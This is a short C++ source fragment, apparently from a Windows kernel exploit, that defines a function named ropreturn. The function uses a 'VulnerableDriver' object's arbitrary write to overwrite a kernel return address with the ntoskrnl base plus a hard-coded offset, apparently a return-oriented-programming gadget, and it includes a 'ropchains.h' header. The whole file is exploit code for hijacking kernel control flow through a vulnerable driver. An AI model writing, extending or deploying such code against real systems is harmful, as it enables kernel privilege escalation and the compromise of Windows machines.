#include "ropchains.h"

void ropreturn(VulnerableDriver& driver, UINT64 ntobase, UINT64 targetret) {
	driver.Write(targetret, ntobase + 0xc1bd22);


}